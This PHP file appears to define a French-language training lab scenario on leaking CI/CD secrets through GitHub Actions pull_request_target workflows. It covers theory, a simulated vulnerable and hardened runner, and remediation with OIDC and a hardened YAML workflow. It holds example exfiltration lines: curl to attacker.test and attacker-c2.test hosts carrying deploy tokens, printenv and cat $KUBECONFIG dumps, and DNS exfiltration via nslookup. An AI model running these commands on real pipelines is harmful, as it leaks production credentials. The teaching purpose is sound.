<?php
/**
 * Scénario 15 : Pipeline CI/CD Compromis & Fuite de Secrets
 * Partie 3 : Software Supply Chain Failures
 */

declare(strict_types=1);

return [
    'part' => 3,
    'part_title' => 'Partie 3 : Software Supply Chain Failures',
    'title' => 'Pipeline CI/CD Compromis & Fuite de Secrets (CI/CD Pipeline Secrets Leak)',
    'owasp' => 'OWASP A08:2021 - Software and Data Integrity Failures / A05:2021 - Security Misconfiguration',
    'cwe' => 'CWE-538 : Insertion of Sensitive Information into Externally-Accessible File or Log & CWE-250 : Execution with Unnecessary Privileges',
    'criticality' => 'CRITIQUE',
    'entry_point' => 'POST /api/cicd-webhook (Event: pull_request_target)',

    'theory' => [
        'definition' => "L'attaque sur les pipelines CI/CD (GitHub Actions, GitLab CI, Jenkins) survient lorsqu'un workflow automatisé déclenché par une contribution externe non approuvée (Pull Request depuis un fork) dispose d'un accès aux secrets de production (tokens de déploiement cloud, clés de signature, identifiants BDD) et exécute des commandes de build non isolées.",
        'technical_context' => "Dans GitHub Actions par exemple, l'événement `pull_request_target` s'exécute dans le contexte du dépôt de base avec accès complet aux `secrets.*`. Si le workflow effectue un `checkout` du code de la Pull Request de l'attaquant et exécute `npm test` ou des scripts shell sans sandbox, l'attaquant peut injecter une commande affichant ou exfiltrant toutes les variables secrètes d'environnement.",
        'ascii_diagram' => <<<'ASCII'
Attaquant crée une Pull Request piégée depuis son fork :
Contenu de test.sh : 'curl https://attacker.test/?leak='$(echo $PROD_DEPLOY_KEY | base64)
                                  |
                                  v
Workflow CI/CD déclenché avec l'événement vulnérable 'pull_request_target' :
  - Injecte les secrets : env: [ PROD_DEPLOY_KEY, AWS_SECRET ]
  - Exécute le script de la PR : ./test.sh
                                  |
                                  v
Les secrets de production sont exfiltrés ou s'affichent en clair dans les logs publics du build !
ASCII,
        'cia_impact' => [
            'confidentiality' => 'Critique : Divulgation des clés maîtresses de l\'infrastructure cloud (AWS, GCP, Kubernetes).',
            'integrity' => 'Critique : Capacité de déployer des conteneurs piégés directement sur l\'environnement de production.',
            'availability' => 'Élevée : Risque de suppression de clusters ou d\'infrastructures cloud.'
        ]
    ],

    'attack' => [
        'step_by_step' => [
            "Étape 1 : L'attaquant inspecte les fichiers de workflows publics (`.github/workflows/*.yml`).",
            "Étape 2 : Il identifie un déclencheur dangereux (`pull_request_target` ou absence de séparation des branches) injectant des secrets dans l'environnement d'exécution des tests.",
            "Étape 3 : Il soumet une Pull Request modifiant les tests unitaires pour y ajouter `env` ou `cat \$KUBECONFIG`.",
            "Étape 4 : Le runner CI exécute la commande et imprime les secrets dans la console publique du build."
        ],
        'interactive_payloads' => [
            [
                'label' => 'Build Légitime (Commit sur main)',
                'type' => 'normal',
                'description' => 'Déploiement interne approuvé exécuté par un mainteneur officiel.',
                'inputs' => [
                    'event_type' => 'push_main',
                    'test_command' => 'npm run test:unit'
                ]
            ],
            [
                'label' => 'Attaque Exfiltration Secrets (PR Externe + printenv)',
                'type' => 'exploit',
                'description' => 'Pull Request depuis un fork externe tentant d\'afficher les secrets CI/CD.',
                'inputs' => [
                    'event_type' => 'pull_request_fork',
                    'test_command' => 'printenv | grep -E "DEPLOY|TOKEN|PASS"'
                ]
            ],
            [
                'label' => 'Tentative Exfiltration Réseau (curl webhook)',
                'type' => 'exploit',
                'description' => 'Tente d\'envoyer le token de déploiement vers un serveur externe.',
                'inputs' => [
                    'event_type' => 'pull_request_fork',
                    'test_command' => 'curl -s https://attacker-c2.test/sink --data "token=$DEPLOY_TOKEN"'
                ]
            ]
        ]
    ],

    'sandbox' => [
        'form_fields' => [
            [
                'name' => 'event_type',
                'label' => 'Événement Déclencheur CI/CD',
                'type' => 'select',
                'options' => [
                    'pull_request_fork' => 'Pull Request depuis un Fork Externe (Untrusted)',
                    'push_main' => 'Push sur la Branche Protégée main (Trusted)'
                ],
                'default' => 'pull_request_fork'
            ],
            [
                'name' => 'test_command',
                'label' => 'Commande exécutée dans le Job de Test',
                'type' => 'text',
                'placeholder' => 'npm test ou printenv',
                'default' => 'printenv | grep -E "DEPLOY|TOKEN|PASS"'
            ]
        ],
        'execute' => function (array $inputs, string $mode, ?PDO $pdo): array {
            $event = $inputs['event_type'] ?? 'pull_request_fork';
            $cmd = trim((string)($inputs['test_command'] ?? 'printenv'));

            $secretsPool = [
                'PROD_DEPLOY_TOKEN' => 'glpat-9x8K1mQp0A2Z9w8X7C6V5B4N3M2L1K0J',
                'DB_PASSWORD' => 'root_secure_pass_2026',
                'AWS_ACCESS_KEY_ID' => 'AKIAIOSFODNN7CIEXAMPLE',
                'AWS_SECRET_ACCESS_KEY' => 'wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY'
            ];

            if ($mode === 'vulnerable') {
                $phpCode = <<<'PHP'
// VULNÉRABILITÉ : Le workflow pull_request_target partage les secrets avec les forks
// et exécute la commande soumise sans filtrage ni masquage
$secrets = load_ci_secrets();
foreach ($secrets as $key => $val) {
    putenv("$key=$val");
}

// Exécution dans le shell du runner sans isolation
$output = shell_exec($testCommand);
echo "=== BUILD LOGS (PUBLIC) ===\n" . $output;
PHP;
                $isExploit = ($event === 'pull_request_fork' && (strpos($cmd, 'printenv') !== false || strpos($cmd, 'grep') !== false || strpos($cmd, 'curl') !== false));

                return [
                    'sql' => 'EXÉCUTION JOB RUNNER CI/CD (pull_request_target)',
                    'php_code' => $phpCode,
                    'result' => [
                        'workflow' => '.github/workflows/ci-build.yml',
                        'trigger' => $event,
                        'executed_command' => $cmd,
                        'build_log_console' => $isExploit ? [
                            'Running command: ' . htmlspecialchars($cmd),
                            'PROD_DEPLOY_TOKEN=glpat-9x8K1mQp0A2Z9w8X7C6V5B4N3M2L1K0J',
                            'DB_PASSWORD=root_secure_pass_2026',
                            'AWS_ACCESS_KEY_ID=AKIAIOSFODNN7CIEXAMPLE',
                            'AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY',
                            'STATUS: Job finished with return code 0'
                        ] : [
                            'Running unit tests...',
                            'PASS tests/AuthTest.php',
                            'PASS tests/SecurityTest.php',
                            'All tests passed (12 assertions)'
                        ]
                    ],
                    'http_status' => 200,
                    'extra_info' => $isExploit ? "FUITE DE SECRETS CRITIQUE : Les variables sensibles de production sont apparues dans les logs publics du runner !" : "Build exécuté."
                ];
            } else {
                $phpCode = <<<'PHP'
// CORRECTION : Cloisonnement strict des workflows et authentification OIDC
// 1. Les PRs externes (forks) s'exécutent sous l'événement standard 'pull_request'
// AUCUN secret n'est fourni au runner pour les forks
if ($isForkPullRequest) {
    $environmentSecrets = []; // Zéro secret exposé
}

// 2. Remplacement des tokens permanents par OIDC (OpenID Connect éphémère)
$oidcToken = request_ephemeral_oidc_token(max_validity: 300);

// 3. Masquage obligatoire des chaînes sensibles dans les journaux
foreach ($environmentSecrets as $val) {
    echo "::add-mask::" . $val . "\n";
}
PHP;
                $isFork = ($event === 'pull_request_fork');

                return [
                    'sql' => 'SÉCURISATION WORKFLOW CI/CD & OIDC',
                    'php_code' => $phpCode,
                    'result' => [
                        'workflow_isolation' => $isFork ? 'FORK DÉTECTÉ : Exécution en bac à sable strict (Zéro secret injecté)' : 'Branche protégée interne validée',
                        'secrets_injected' => $isFork ? 'AUCUN (Environnement de test isolé)' : 'Tokens éphémères OIDC à durée de vie 5 min',
                        'build_log_console' => [
                            'Executing step: ' . htmlspecialchars($cmd),
                            'Masking enabled: *** [REDACTED SECRET]',
                            $isFork ? 'Environment variables: PROD_DEPLOY_TOKEN=[NON DÉFINI] DB_PASSWORD=[NON DÉFINI]' : 'Auth: Verified via GitHub OIDC Token',
                            'Job finished cleanly'
                        ]
                    ],
                    'http_status' => 200,
                    'extra_info' => "Sécurisation CI/CD validée : Les PRs externes n'ont aucun accès aux secrets. Masquage automatique actif."
                ];
            }
        }
    ],

    'remediation' => [
        'why_it_works' => "La sécurisation des pipelines CI/CD repose sur 3 principes stricts : (1) Ne jamais utiliser `pull_request_target` pour compiler du code non revu issu d'un fork. Utiliser `pull_request` qui s'exécute avec des permissions en lecture seule et sans accès aux secrets d'environnement. (2) Remplacer les clés statiques à longue durée de vie (`AWS_SECRET_ACCESS_KEY`, tokens statiques) par des identités fédérées **OIDC (OpenID Connect)** qui génèrent des jetons d'accès éphémères valides uniquement quelques minutes. (3) Activer le masquage des secrets dans les logs de sortie (`::add-mask::`).",
        'why_blacklist_fails' => "Filtrer la commande soumise pour interdire 'printenv' ou 'curl' est vain : un attaquant peut extraire un secret via `xxd`, Python, Perl, une erreur volontaire de compilation ou une requête DNS sortante (`nslookup \$SECRET.attacker.test`).",
        'code_sample' => <<<'YAML'
# Workflow durci pour contributions externes
name: CI Pull Request Check
on:
  pull_request: # Événement sans accès aux secrets de production
    branches: [ main ]

jobs:
  test:
    runs-on: ubuntu-latest
    permissions:
      contents: read # Permissions minimales strictes
    steps:
      - uses: actions/checkout@v4
      - name: Run Test Suite
        run: |
          npm ci --ignore-scripts
          npm test
YAML
    ]
];